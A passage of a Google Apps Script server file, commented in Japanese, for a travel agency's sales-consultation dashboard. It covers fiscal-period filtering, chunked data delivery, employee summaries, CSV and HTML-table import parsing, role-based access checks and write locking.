      periods: periods,
      // 画面の見出し・「表示中」の案内・「表示する期」の切り替え用
      fiscal: {
        periodNumber: term.periodNumber,
        label: term.label,
        displayFrom: term.from,
        isCurrent: term.isCurrent,
        periodLabels: periods.map(function (p) { return p.label; }),
        terms: getFiscalTerms_().map(function (t) { return { periodNumber: t.periodNumber, label: t.label, isCurrent: t.isCurrent }; })
      }
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 画面で切り替えて表示できる「期（11月始まりの1年）」の一覧を、新しい順に返す。
 * 保存期間（getRecentPeriods_）に含まれる期だけ。標準では 当期＋前期。
 * from／to は、その期の対象年月日の範囲（当期は未来の日付も含めるため to を持たない）。
 */
function getFiscalTerms_() {
  const byNo = {};
  const order = [];
  getRecentPeriods_().forEach(function (p) {
    if (!byNo[p.periodNumber]) { byNo[p.periodNumber] = []; order.push(p.periodNumber); }
    byNo[p.periodNumber].push(p);
  });
  const newest = order[order.length - 1];
  return order.slice().reverse().map(function (no) {
    const halves = byNo[no];
    const startYear = FISCAL_BASE_START_CAL_YEAR + (no - FISCAL_BASE_PERIOD);
    return {
      periodNumber: no,
      label: fiscalYearLabel_(no),
      isCurrent: no === newest,
      from: periodStartDate_(no, halves[0].half),
      to: no === newest ? '99999999' : (startYear + 1) + '1031'
    };
  });
}

/** 期の番号から表示対象の期を決める。未指定は当期。保存期間に含まれない期は例外 */
function resolveFiscalTerm_(fyNumber) {
  const terms = getFiscalTerms_();
  if (fyNumber === undefined || fyNumber === null || fyNumber === '') return terms[0];
  const n = Number(fyNumber);
  const found = terms.filter(function (t) { return t.periodNumber === n; })[0];
  if (!found) throw new Error('指定された期は表示できません（表示できるのは ' + terms.map(function (t) { return t.label; }).join('、') + ' です）。');
  return found;
}

/**
 * 指定した期（上期／下期）の開始日を "YYYYMMDD" で返す。
 * ・上期は その期の開始暦年の11月1日（例：46期上期 → 2025-11-01）
 * ・下期は その翌暦年の5月1日   （例：46期下期 → 2026-05-01）
 */
function periodStartDate_(periodNumber, half) {
  const fiscalStartCalYear = FISCAL_BASE_START_CAL_YEAR + (periodNumber - FISCAL_BASE_PERIOD);
  return half === 'first_half'
    ? fiscalStartCalYear + '1101'
    : (fiscalStartCalYear + 1) + '0501';
}

/**
 * 保存対象期間（直近2年）の開始日を "YYYYMMDD" で返す。この日付より前の対象年月日は
 * リセールリスト・個人別サマリのいずれからも対象外とする。
 * 最古の期が下期の場合（今日が上期＝11月〜4月のとき）は、その下期の開始日である
 * 5月1日が境界になる。ここを常に11月1日にしてしまうと、期タブに存在しない半年分の
 * データがリセールリストにだけ残り、両画面の「直近2年」がずれてしまう。
 */
function getRetentionCutoffDate_() {
  const oldest = getRecentPeriods_()[0];
  return periodStartDate_(oldest.periodNumber, oldest.half);
}

/**
 * 1店舗ぶんの生データを、画面用の行オブジェクトにして返す（保存期間外・空行・エラー値の行は除く）。
 * getDashboardData（一括）と getDashboardChunk（分割）の共通処理。
 */
function collectDashboardRowsForShop_(ss, shop, cutoffDate, term) {
  const result = [];
  const errorTokens = ['#NUM!', '#REF!', '#N/A', '#VALUE!', '#DIV/0!', '#NAME?', '#NULL!', '#ERROR!'];
  const lastCol = HEADERS_MAIN.length;
  const sheet = ss.getSheetByName(shop.name);
  if (!sheet) return result;

  const lastRow = sheet.getLastRow();
  if (lastRow < 2) return result;

  const values = sheet.getRange(2, 1, lastRow - 1, lastCol).getValues();

  for (let i = 0; i < values.length; i++) {
    const row = values[i];

    const isBlank = row.every(function (cell) { return cell === '' || cell === null; });
    if (isBlank) continue;

    const hasError = row.some(function (cell) {
      return typeof cell === 'string' && errorTokens.indexOf(cell) !== -1;
    });
    if (hasError) continue;

    // 保存期間（表示範囲）より前のデータは対象外
    const targetDate = normalizeTargetDate_(row[4]); // 対象年月日（5列目）
    if (targetDate && targetDate < cutoffDate) continue;
    // 表示する期（term）の指定があるときは、その期の日付の行だけ。日付として読めない行は当期にだけ出す
    if (term) {
      if (/^\d{8}$/.test(targetDate)) {
        if (targetDate < term.from || targetDate > term.to) continue;
      } else if (!term.isCurrent) {
        continue;
      }
    }

    const obj = {};
    for (let c = 0; c < lastCol; c++) {
      // 画面で使わない列は送らない（件数が増えるほど通信量に効く）
      if (PAYLOAD_SKIP_COLUMNS[HEADERS_MAIN[c]]) continue;
      obj[HEADERS_MAIN[c]] = serializeCellValue_(row[c]);
    }
    obj['対象年月日'] = targetDate; // 画面側の日付絞り込み・アラート判定もYYYYMMDD前提のため、そろえた値を渡す
    obj.__sheetName = shop.name;
    obj.__rowIndex = i + 2; // スプレッドシート上の物理行番号（2行目スタート）
    obj['エリア名'] = shop.area || ''; // 店舗マスタのエリア区分（店舗単位の属性のため行データ自体には持たない）

    result.push(obj);
  }
  return result;
}

/**
 * ③ 全店舗シートの生データを統合・クリーニングして返す（ダッシュボードの主データソース）。
 * 直近2年（＝保存期間）より前の対象年月日の行は除外する。
 * ※全社規模（60店舗・約17万行）では1回の応答が大きくなりすぎるため、画面は下の
 *   getDashboardPlan / getDashboardChunk（店舗ごとに分割・圧縮）で取得する。
 *   この関数は互換用に残している。
 */
function getDashboardData() {
  try {
    const ctx = getCurrentUserContext_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const shopList = filterShopsByScope_(getShopList_(), ctx);
    const cutoffDate = getRetentionCutoffDate_();
    let result = [];
    shopList.forEach(function (shop) {
      result = result.concat(collectDashboardRowsForShop_(ss, shop, cutoffDate));
    });
    return { success: true, data: result, count: result.length, userContext: ctx };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// ---- ダッシュボードデータの分割取得（全社規模でも1回の通信を小さく保つ） ---------------
// 60店舗×2年分（約17万行）を1回で返すと約100MBになり、通信・画面ともに止まってしまうため、
// 閲覧できる店舗を数店舗ずつのグループに分け、グループごとに「列名＋値の配列」を
// gzip圧縮して返す（約1/30）。画面側で順番どおりに組み立て直す。
const DASHBOARD_CHUNK_SHOPS = 5;      // 1回の取得で読む店舗数
const DASHBOARD_CHUNK_MAX_SHOPS = 12; // 1回の取得で受け付ける店舗数の上限（不正な呼び出し対策）

/** 画面へ送る列（HEADERS_MAIN から送らない列を除き、末尾に内部用の3項目を付ける） */
function dashboardColumns_() {
  const cols = [];
  HEADERS_MAIN.forEach(function (h) { if (!PAYLOAD_SKIP_COLUMNS[h]) cols.push(h); });
  return cols.concat(['__sheetName', '__rowIndex', 'エリア名']);
}

/** 閲覧できる店舗を取得グループに分けて返す。画面はこの順に getDashboardChunk を呼ぶ。 */
function getDashboardPlan(fyNumber) {
  try {
    resolveFiscalTerm_(fyNumber); // 表示できない期の指定は拒否
    const ctx = getCurrentUserContext_();
    const names = filterShopsByScope_(getShopList_(), ctx).map(function (s) { return s.name; });
    const groups = [];
    for (let i = 0; i < names.length; i += DASHBOARD_CHUNK_SHOPS) {
      groups.push(names.slice(i, i + DASHBOARD_CHUNK_SHOPS));
    }
    return { success: true, groups: groups, shopCount: names.length };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 指定した店舗（閲覧できる範囲のみ）の行を返す。
 * @param {string[]} shopNames 店舗シート名（getDashboardPlan の1グループ）
 * @param {boolean} useGzip trueなら gzip＋base64 の文字列で返す（画面側が解凍できる場合）
 */
function getDashboardChunk(shopNames, useGzip, fyNumber) {
  try {
    if (!Array.isArray(shopNames) || shopNames.length === 0 || shopNames.length > DASHBOARD_CHUNK_MAX_SHOPS ||
        shopNames.some(function (n) { return typeof n !== 'string'; })) {
      throw new Error('取得する店舗の指定が正しくありません。');
    }
    const term = resolveFiscalTerm_(fyNumber);
    const ctx = getCurrentUserContext_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const allShops = getShopList_();
    const cutoffDate = getRetentionCutoffDate_();
    const cols = dashboardColumns_();
    let rows = [];
    shopNames.forEach(function (name) {
      const shopName = String(name);
      assertShopInScope_(shopName, allShops, ctx); // 範囲外・存在しない店舗は拒否
      const shop = allShops.filter(function (s) { return s.name === shopName; })[0];
      collectDashboardRowsForShop_(ss, shop, cutoffDate, term).forEach(function (obj) {
        rows.push(cols.map(function (c) { return obj[c]; }));
      });
    });
    if (useGzip) {
      const json = JSON.stringify(rows);
      const gz = Utilities.gzip(Utilities.newBlob(json, 'application/json', 'rows.json'));
      return { success: true, count: rows.length, cols: cols, encoding: 'gzip-base64', payload: Utilities.base64Encode(gz.getBytes()) };
    }
    return { success: true, count: rows.length, cols: cols, encoding: 'json', rows: rows };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 統計値（未成約数／リセール数／リセール中／成約件数／PAX数）を1行分のデータからバケットへ加算する。
 * ・未成約数：このバケットに属する全行数（＝分母。リセール継続率＝リセール数÷未成約数の算出に使用）
 * ・リセール数：リセール列が「〇」の行数（＝リセールアクション数）
 */
function accumulateEmployeeStats_(bucket, resale, sts, pax) {
  bucket['未成約数'] += 1;
  if (resale === '〇') bucket['リセール数'] += 1;
  if (sts === 'リセール中') bucket['リセール中'] += 1;
  if (sts === '成約') {
    bucket['成約件数'] += 1;
    bucket['PAX数'] += Number(pax) || 0;
  }
}

/**
 * ④ 個人別サマリを店舗データ＋スタッフマスタから動的に集計して返す。
 * 表示可能な期は直近2年（4半期）に限定される（getAvailablePeriods() 参照）。
 * 各社員の集計値は選択された期（1半期）のみを対象にしたシンプルな値（月次内訳なし）で返す。
 * @param {string} periodKey "46_first_half" のような "<期番号>_first_half|second_half" 形式
 */
function getEmployeeSummary(periodKey) {
  try {
    const ctx = getCurrentUserContext_();

    const recentPeriods = getRecentPeriods_();
    const target = recentPeriods.filter(function (p) { return p.key === periodKey; })[0]
      || recentPeriods[recentPeriods.length - 1]; // 不正・未指定の場合は最新期にフォールバック

    const allShops = getShopList_();
    const allShopByCode = {};
    allShops.forEach(function (s) { allShopByCode[s.code] = s; });
    const shopList = filterShopsByScope_(allShops, ctx);
    const shopNameByCode = {};
    shopList.forEach(function (s) { shopNameByCode[s.code] = s.name; });

    const employeesByKey = {};
    const order = [];

    const ensureEmployee = function (officeCode, empNo, empName) {
      // 社員番号が桁落ちしていても同一人物としてまとめる（01234 と 1234 を分けない）
      const key = employeeKey_(empNo, empName);
      if (!employeesByKey[key]) {
        const code = normalizeOfficeCode_(officeCode);
        employeesByKey[key] = {
          officeCode: code,
          officeName: officeNameForCode_(code, shopNameByCode),
          areaName: (allShopByCode[code] && allShopByCode[code].area) || '',
          employeeNo: normalizeEmployeeNo_(empNo),
          employeeName: empName,
          stats: { '未成約数': 0, 'リセール数': 0, 'リセール中': 0, '成約件数': 0, 'PAX数': 0 }
        };
        order.push(key);
      }
      return employeesByKey[key];
    };

    // スタッフマスタ登録分は、実績が無くても一覧に表示されるよう先に確保しておく
    // （閲覧できる範囲（自店舗／自エリア／全エリア）のスタッフだけに絞り込む）
    getStaffMasterRows_().forEach(function (s) {
      if (!s.active) return;
      if (!isOfficeInScope_(ctx, s.officeCode, allShopByCode)) return;
      ensureEmployee(s.officeCode, s.employeeNo, s.employeeName);
    });

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    shopList.forEach(function (shop) {
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet) return;

      const lastRow = sheet.getLastRow();
      if (lastRow < 2) return;

      const values = sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();
      values.forEach(function (row) {
        const resale = row[0];
        const sts = row[1];
        const pax = row[2];
        const targetDate = normalizeTargetDate_(row[4]); // 対象年月日（実際の年を含む。会計期の判定に使用）
        const empNo = row[6];
        const empName = row[7];
        if ((empNo === '' || empNo === null) && (empName === '' || empName === null)) return;

        const info = getFiscalPeriodInfo_(targetDate);
        if (!info || info.periodNumber !== target.periodNumber || info.half !== target.half) return;

        const emp = ensureEmployee(shop.code, empNo, empName);
        accumulateEmployeeStats_(emp.stats, resale, sts, pax);
      });
    });

    const employees = order.map(function (key) { return employeesByKey[key]; });

    return { success: true, period: { key: target.key, label: target.label }, availablePeriods: recentPeriods, employees: employees, userContext: ctx };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 対象の店舗シートを、現在のユーザーが閲覧・編集してよいかを検証する。
 * 一般は自店舗のみ、管理者は自エリアのみ、AL・マスタ管理は全エリア操作できる。
 * 画面上は他店舗の行がそもそも表示されないが、google.script.run は
 * ブラウザから直接呼び出せてしまうため、サーバー側でも必ず検証する。
 */
function assertShopInScope_(sheetName, shopListOpt, ctxOpt) {
  // まとめて保存のように同じ確認を何度も行う処理は、店舗一覧と権限を1回だけ読み込んで渡せる
  const shopList = shopListOpt || getShopList_();
  const shop = shopList.filter(function (s) { return s.name === sheetName; })[0];
  if (!shop) {
    throw new Error('不正な店舗名です: ' + sheetName);
  }
  const ctx = ctxOpt || getCurrentUserContext_();
  if (!isShopInScope_(ctx, shop)) {
    throw new Error((ctx.scope === 'area' ? '他エリアのデータは操作できません（自エリアのみ操作可能です）: '
      : '他店舗のデータは操作できません（自店舗のみ操作可能です）: ') + sheetName);
  }
}

/**
 * 「新規相談登録」で担当スタッフを検索・選択するための一覧を返す。
 * 表記ゆれ（社員番号・社員名の手入力ミス）を防ぐため、新規登録の担当者は
 * 自由入力ではなくこの一覧から選ばせる。閲覧できる範囲は権限に準じ、
 * 一般は自店舗のみ・管理者は自エリアのみ・AL以上は全エリアが対象。
 * 本部（店舗を持たない）スタッフは実績データを持てないため対象外。
 */
function getActiveStaffForSelection() {
  try {
    const ctx = getCurrentUserContext_();
    const shopList = getShopList_();
    const shopNameByCode = {};
    const shopByCode = {};
    shopList.forEach(function (s) { shopNameByCode[s.code] = s.name; shopByCode[s.code] = s; });

    const staff = getStaffMasterRows_().filter(function (s) {
      if (!s.active) return false;
      if (isHqOfficeCode_(s.officeCode)) return false;
      if (!shopNameByCode[s.officeCode]) return false;
      if (!isShopInScope_(ctx, shopByCode[s.officeCode])) return false;
      return true;
    });

    return {
      success: true,
      staff: staff.map(function (s) {
        return {
          rowIndex: s.rowIndex,
          officeCode: s.officeCode,
          officeName: shopNameByCode[s.officeCode],
          employeeNo: s.employeeNo,
          employeeName: s.employeeName
        };
      })
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * ⑤ 新規相談登録フォームから送信されたデータを、対象店舗シートへ1行追記する。
 * 営業日報CSVに出てこない相談（飛び込み等）を手入力で登録するための窓口。
 * 表記ゆれを防ぐため、担当スタッフは自由入力ではなくスタッフマスタ上の行番号
 * （staffRowIndex、getActiveStaffForSelection()で取得した一覧から選ぶ）で指定する。
 * 営業所コード・社員番号・社員名はクライアントから受け取った文字列を一切使わず、
 * 必ずスタッフマスタの現在値をサーバー側で読み直して書き込む。
 * @param {Object} rowObject 27列ヘッダー名をキーとするオブジェクト（sheetName・
 *   営業所コード・社員番号・社員名は不要。staffRowIndexから解決するため無視される）
 * @param {number} staffRowIndex 担当スタッフの、スタッフマスタ上の行番号
 */
function addUncontractedData(rowObject, staffRowIndex, expectedStaff) {
  return lockedEndpoint_(function () { return addUncontractedDataImpl_(rowObject, staffRowIndex, expectedStaff); });
}

/** addUncontractedData の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function addUncontractedDataImpl_(rowObject, staffRowIndex, expectedStaff) {
  try {
    const rIdx = parseInt(staffRowIndex, 10);
    if (isNaN(rIdx) || rIdx < 2) {
      throw new Error('担当スタッフが指定されていません。');
    }
    const staff = getStaffMasterRows_().filter(function (s) { return s.rowIndex === rIdx; })[0];
    if (!staff || !staff.active) {
      throw new Error('指定された担当スタッフが見つかりません（マスタから削除・無効化された可能性があります）。');
    }
    assertStaffRowIdentity_(staff, expectedStaff);
    if (isHqOfficeCode_(staff.officeCode)) {
      throw new Error('本部所属のスタッフは実績データを持てないため、担当者に指定できません。');
    }
    const shop = getShopList_().filter(function (s) { return s.code === staff.officeCode; })[0];
    if (!shop) {
      throw new Error('担当スタッフの所属店舗が見つかりません: ' + staff.officeCode);
    }
    const sheetName = shop.name;
    assertShopInScope_(sheetName);

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(sheetName);
    if (!sheet) {
      throw new Error('シートが見つかりません: ' + sheetName);
    }

    // 27列の共通カラム順に、送信オブジェクトの値をマッピングして1次元配列を作成
    const newRow = HEADERS_MAIN.map(function (header) {
      const v = rowObject ? rowObject[header] : undefined;
      return (v === undefined || v === null) ? '' : v;
    });
    // 営業所コード・社員番号・社員名は自由入力を使わず、スタッフマスタの現在値で確定する
    // （表記ゆれ・入力ミスの再発を防ぐため、ここだけはrowObjectの値を無視して上書きする）
    newRow[HEADERS_MAIN.indexOf('営業所コード')] = staff.officeCode;
    newRow[HEADERS_MAIN.indexOf('社員番号')] = staff.employeeNo;
    newRow[HEADERS_MAIN.indexOf('社員名')] = staff.employeeName;

    // 「対象年月日」（YYYYMMDD）から月（2桁文字列）を自動抽出し、「月」列（4列目）へ反映
    const targetDate = normalizeTargetDate_(rowObject && rowObject['対象年月日']);
    if (!isValidYmd_(targetDate)) {
      throw new Error('対象年月日を正しい日付で入力してください（入力値: ' + (rowObject && rowObject['対象年月日']) + '）');
    }
    if (targetDate < getRetentionCutoffDate_()) {
      throw new Error('その日付（' + targetDate + '）は表示範囲より前の期のため登録できません（画面に出ず、次回のアーカイブで退避されてしまいます）。' +
        '表示できる期：' + getFiscalTerms_().map(function (t) { return t.label; }).join('、') + '。');
    }
    newRow[HEADERS_MAIN.indexOf('対象年月日')] = targetDate;
    newRow[3] = targetDate.substring(4, 6);

    const lastRow = sheet.getLastRow();
    const targetRowIndex = lastRow + 1;
    ensureRowCapacity_(sheet, targetRowIndex);
    setValuesSafe_(sheet.getRange(targetRowIndex, 1, 1, HEADERS_MAIN.length), [newRow]);
    // 営業所コード・社員番号は桁落ちしてはいけない列のため、念のためテキスト書式にしておく
    ['営業所コード', '社員番号'].forEach(function (col) {
      const c = HEADERS_MAIN.indexOf(col) + 1;
      sheet.getRange(targetRowIndex, c).setNumberFormat('@');
    });

    return {
      success: true,
      sheetName: sheetName,
      rowIndex: targetRowIndex,
      row: newRow
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// ---- 取り込みファイルの形式判定・解析 ---------------------------------------

/**
 * ヘッダー名の表記ゆれを吸収する。営業日報のエクスポートは環境によって
 * 前後の空白・全角空白・BOM・引用符が混ざることがあるため、比較前に取り除く。
 */
function normalizeHeaderName_(value) {
  return String(value === null || value === undefined ? '' : value)
    .replace(/^\uFEFF/, '')       // 先頭のBOM
    .replace(/[　\s]+/g, '')  // 全角・半角の空白
    .replace(/^["']|["']$/g, '')  // 前後の引用符
    .trim();
}

/** 行のいずれかのセルが指定のヘッダー名と一致するか */
function rowContainsHeader_(row, headerName) {
  if (!row || !row.length) return false;
  for (let i = 0; i < row.length; i++) {
    if (normalizeHeaderName_(row[i]) === headerName) return true;
  }
  return false;
}

/** エラーメッセージ用に、実際に読み取れた行の先頭数セルを短く表示する */
function summarizeRowForError_(row) {
  if (!row || !row.length) return '（空）';
  const cells = row.slice(0, 6).map(function (c) {
    const s = String(c === null || c === undefined ? '' : c).trim();
    return s.length > 20 ? s.substring(0, 20) + '…' : (s || '（空）');
  });
  return cells.join(' / ') + (row.length > 6 ? ' …（全' + row.length + '列）' : '');
}

/**
 * Excelのブック形式（バイナリ）をテキストとして読み込んでしまった場合に、
 * 「ヘッダーが見つかりません」ではなく原因が分かるメッセージで止める。
 * .xls は OLE2 複合ドキュメント、.xlsx は ZIP なので、先頭のシグネチャで判別できる。
 */
function assertNotBinaryWorkbook_(text) {
  const str = String(text);
  const head = str.substring(0, 4);

  // .xlsx / .zip は先頭が "PK"。ASCII文字なのでどの文字コードで読んでもそのまま残る。
  const isZip = head.charCodeAt(0) === 0x50 && head.charCodeAt(1) === 0x4B &&
                (head.charCodeAt(2) === 0x03 || head.charCodeAt(2) === 0x05 || head.charCodeAt(2) === 0x07);

  // .xls（OLE2複合ドキュメント）は先頭バイトの化け方が文字コードによって変わるため、
  // より確実な特徴で判定する。バイナリには必ずNUL文字が含まれ、テキストのCSVには含まれない。
  const isBinary = str.substring(0, 4096).indexOf('\u0000') !== -1;

  if (isZip || isBinary) {
    throw new Error(
      'このファイルはExcelのブック形式（' + (isZip ? '.xlsx' : '.xls') + '）など、' +
      'テキストではないファイルのようです。そのままでは取り込めません。\n' +
      'Excelで開いたあと「ファイル」→「名前を付けて保存」と進み、\n' +
      'ファイルの種類で「CSV UTF-8（コンマ区切り）(*.csv)」を選んで保存し直してから、\n' +
      'その .csv ファイルを取り込んでください。'
    );
  }
}

/**
 * 取り込みファイルのテキストを行の配列に変換する。
 * 営業日報のエクスポートは環境によって次のいずれの形式にもなり得るため、中身を見て自動判別する。
 *   ・カンマ区切り（一般的なCSV）
 *   ・タブ区切り（「Excel出力」で拡張子が .xls のままタブ区切りテキストが出力される場合）
 *   ・セミコロン区切り
 *   ・HTMLの<table>（同じく拡張子が .xls のままHTMLが出力される場合）
 */
function parseImportTable_(text) {
  if (/<\s*table[\s>]/i.test(text)) {
    return parseHtmlTable_(text);
  }
  const delimiter = detectDelimiter_(text);
  return Utilities.parseCsv(text, delimiter);
}

/** ヘッダー行を手がかりに区切り文字（カンマ／タブ／セミコロン）を推定する */
function detectDelimiter_(text) {
  const lines = String(text).split(/\r\n|\r|\n/);
  let sample = '';
  for (let i = 0; i < lines.length && i < 100; i++) {
    if (lines[i].indexOf('対象年月日') !== -1) { sample = lines[i]; break; }
  }
  if (!sample) {
    // ヘッダーが見つからない場合は、内容のある先頭数行をまとめて判定材料にする
    sample = lines.filter(function (l) { return l.trim() !== ''; }).slice(0, 5).join('\n');
  }
  let best = ',';
  let bestCount = 0;
  [',', '\t', ';'].forEach(function (d) {
    const count = sample.split(d).length - 1;
    if (count > bestCount) { bestCount = count; best = d; }
  });
  return best;
}

/** HTML形式（<table>）のエクスポートを行の配列に変換する */
function parseHtmlTable_(html) {
  const rows = [];
  const trRe = /<\s*tr[^>]*>([\s\S]*?)<\s*\/\s*tr\s*>/gi;
  let trMatch;
  while ((trMatch = trRe.exec(html)) !== null) {
    const cells = [];
    const tdRe = /<\s*(td|th)[^>]*>([\s\S]*?)<\s*\/\s*(?:td|th)\s*>/gi;
    let tdMatch;
    while ((tdMatch = tdRe.exec(trMatch[1])) !== null) {
      cells.push(htmlCellToText_(tdMatch[2]));
    }
    if (cells.length > 0) rows.push(cells);
  }
  return rows;
}

/** HTMLのセル内容からタグと実体参照を取り除いてテキストにする */
function htmlCellToText_(cell) {
  return String(cell)
    .replace(/<\s*br\s*\/?\s*>/gi, ' ')
    .replace(/<[^>]*>/g, '')
    .replace(/&nbsp;/gi, ' ')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#39;/g, "'")
    .replace(/&amp;/gi, '&') // 実体参照の二重展開を避けるため最後に処理する
    .trim();
}

/**
 * 営業日報から抽出したCSVを一括投入する（マスタ管理者のみ実行可能）。
 * ・CSVはメタ情報の行が先頭に含まれていても構わない（先頭セルが「対象年月日」の行をヘッダー行として自動検出）。
 * ・実際の営業日報CSVは以下の33列を含むが、ヘッダー名で参照するため列の並び順やCSV側の
 *   追加列（未成約理由(小)・方面・国名・都市名・エージェント・出発日・キャリア・ホテル・
 *   媒体カテゴリ名・媒体名・旅行目的(大)・大学名・企業名・本部コード・本部名・エリアコード・
 *   営業所名・班コード・班名など）があっても影響を受けない。
 *   このシステムが実際に取り込むのは次の12列のみ：
 *     対象年月日・営業所コード・営業所名・社員番号・社員名・未成約理由(大)・都市コード・
 *     種別・出発年月・旅行目的(小)・接客方法・HIS利用歴・詳細
 *   （営業所名は店舗マスタの店舗名として使う。行データには保存しない）
 *   （「エリア名」も店舗単位の属性として店舗マスタ側に取り込む。多店舗展開時に店舗をエリアで
 *     束ねて絞り込めるようにするためで、こちらも1行ごとのデータには保存しない）
 *   （「予約番号」はCSVからは取り込まず、成約時に「新規相談登録」画面等から手入力する運用）
 * ・「営業所コード」列の値から投入先の店舗シートを判定する。未登録の営業所コードは
 *   仮の店舗名で店舗マスタへ自動登録される（店舗・スタッフの登録は基本CSVインポートから行う運用のため）。
 * ・社員番号＋社員名の組み合わせがスタッフマスタに無い場合も、一般権限で自動登録する。
 * ・重複判定キー（対象年月日＋営業所コード＋社員番号＋都市コード＋出発年月）が完全一致する行は、
 *   シート内の既存データ・および今回の取り込みバッチ内の両方に対してスキップする。
 * ・「対象年月日」から「月」列を自動導出し、リセール／STS／予約番号等の管理列は空欄（未対応）として投入する。
 * @param {string} csvText CSVファイルの中身（テキスト）
 */
function importUncontractedCsv(csvText, fileName) {
  return lockedEndpoint_(function () { return importUncontractedCsvImpl_(csvText, fileName); });
}

/** importUncontractedCsv の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function importUncontractedCsvImpl_(csvText, fileName) {
  try {
    assertCanImportCsv_();

    if (!csvText || typeof csvText !== 'string') {
      throw new Error('CSVデータが空です。');
    }

    assertNotBinaryWorkbook_(csvText);

    const rows = parseImportTable_(csvText);
    if (!rows || rows.length === 0) {
      throw new Error('ファイルの解析結果が空でした。');
    }
    return importParsedRows_(rows, fileName);
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * 画面へ返すエラー文を作る。スタックトレース（内部のコード位置）は利用者に見せても
 * 対処の役に立たず分かりにくいだけなので、メッセージだけを返し、詳細は実行ログに残す。
 */
function errorForClient_(err) {
  try { console.error(String(err && err.stack ? err.stack : err)); } catch (e) { /* ログ出力の失敗は無視 */ }
  return String(err && err.message ? err.message : err);
}

// ============================================================================
// 同時実行の制御
// ----------------------------------------------------------------------------
// 全社（多店舗）で同時に保存・CSV取り込み・アーカイブなどが走っても、互いの書き込みを
// 上書きしたり、別の行へ書き込んだりしないよう、データを書き換える処理は1件ずつ順番に
// 実行する（Apps Scriptのスクリプトロック）。読み取りだけの処理はロックしない。
// ============================================================================
const DATA_LOCK_TIMEOUT_MS = 30000;
const DATA_LOCK_BUSY_MESSAGE =
  'ほかの方の保存・取り込み処理が実行中のため、今回は処理できませんでした。数十秒おいてから、もう一度お試しください。';
let dataLockDepth_ = 0; // 同じ実行の中で既にロックを持っているか（入れ子呼び出しで二重取得しないため）

/** データを書き換える処理を、スクリプトロックを取ったうえで実行する。取れなければ例外。 */
function withDataLock_(fn) {
  if (dataLockDepth_ > 0) return fn();
  const lock = LockService.getScriptLock();
  if (!lock.tryLock(DATA_LOCK_TIMEOUT_MS)) {
    throw new Error(DATA_LOCK_BUSY_MESSAGE);
  }
  dataLockDepth_++;
  try {
    return fn();
  } finally {
    dataLockDepth_--;
    // 書き込みは遅れて反映されることがあるため、次の処理が古い内容を読まないよう
    // ロックを放す前に確定させる（Google推奨の手順）
    SpreadsheetApp.flush();
    lock.releaseLock();
  }
}

/** 画面から呼ばれる書き込みAPI用。ロックが取れなかった場合も画面へ分かるメッセージで返す。 */
function lockedEndpoint_(fn) {
  try {
    return withDataLock_(fn);
  } catch (err) {
    return { success: false, error: err.message };
  }
}

/**
 * サーバー側（このファイル）の版数。画面ファイルと対で更新する。
 * 画面だけ新しくしてCode.gsが古いままだと、新機能の呼び出しが
 * 「is not a function」という分かりにくいエラーになるため、
 * 画面側から版数を確認できるようにしている。
 */
const SERVER_VERSION = '2026-12-27';

/**
 * サーバー側の版数を返す。画面側は、自分が期待する版数と一致するかを起動時に確認する。
 * 権限に関係なく呼べる（更新漏れは誰の画面でも起こりうるため）。
 */
function getServerVersion() {
  return { success: true, version: SERVER_VERSION };
}

/** CSV取込の権限チェック（テキスト・Excelブックの両方から使う） */
function assertCanImportCsv_() {
  const ctx = getCurrentUserContext_();
  if (!ctx.canImportCsv) {
    throw new Error(permissionDeniedMessage_('CSVインポート', ctx, STAFF_EDIT_ROLES_TEXT));
  }
}

/** スタッフの編集・CSV取込ができる権限の案内文 */
const STAFF_EDIT_ROLES_TEXT = '「マスタ管理」「AL」「管理者」（スタッフマスタに登録済みの方）';

/** スタッフ編集の権限確認（マスタ管理・登録済みのAL・管理者） */
function assertCanEditStaff_() {
  const ctx = getCurrentUserContext_();
  if (!ctx.canEditStaff) {
    throw new Error(permissionDeniedMessage_('スタッフの編集', ctx, STAFF_EDIT_ROLES_TEXT));
  }
  return ctx;
}

/** 権限の強さ（数字が大きいほど強い） */
function roleRank_(role) {
  return ({ '一般': 0, '管理者': 1, 'AL': 2, 'マスタ管理': 3 })[role] || 0;
}

/** その権限のスタッフが付けられる権限レベル（マスタ以外は、自分以下で「マスタ管理」は付けられない） */
function assignableRoles_(ctx) {
  if (ctx.canManageMaster) return [ROLE_GENERAL, ROLE_MANAGER, ROLE_AL, ROLE_MASTER];
  const limit = roleRank_(ctx.role);
  return [ROLE_GENERAL, ROLE_MANAGER, ROLE_AL].filter(function (r) { return roleRank_(r) <= limit; });
}

/**
 * スタッフ1人の行（所属店舗・権限）を、この人が編集してよいかを判定する（例外は投げない）。
 * マスタ管理は常に可。AL・管理者は、閲覧できる範囲（全エリア／自エリア）の店舗に所属し、
 * かつ自分以下の権限のスタッフだけ。本部所属はマスタ管理のみ。
 * @return {string} 編集できないときはその理由。編集できるときは空文字
 */
function staffEditDenialReason_(ctx, officeCode, role, shopByCode, rowAccount) {
  if (ctx.canManageMaster) return '';
  if (!ctx.canEditStaff) return 'スタッフの編集権限がありません。';
  // 自分自身の行は、マスタ以外は編集・削除できない（行を消す・アドレスを外すと「未登録」扱いになり、権限が変わってしまうため）
  if (rowAccount && ctx.email && String(rowAccount).trim().toLowerCase() === String(ctx.email).trim().toLowerCase()) {
    return 'ご自身の登録は、ご自身では編集・削除できません。マスタ管理者に依頼してください。';
  }
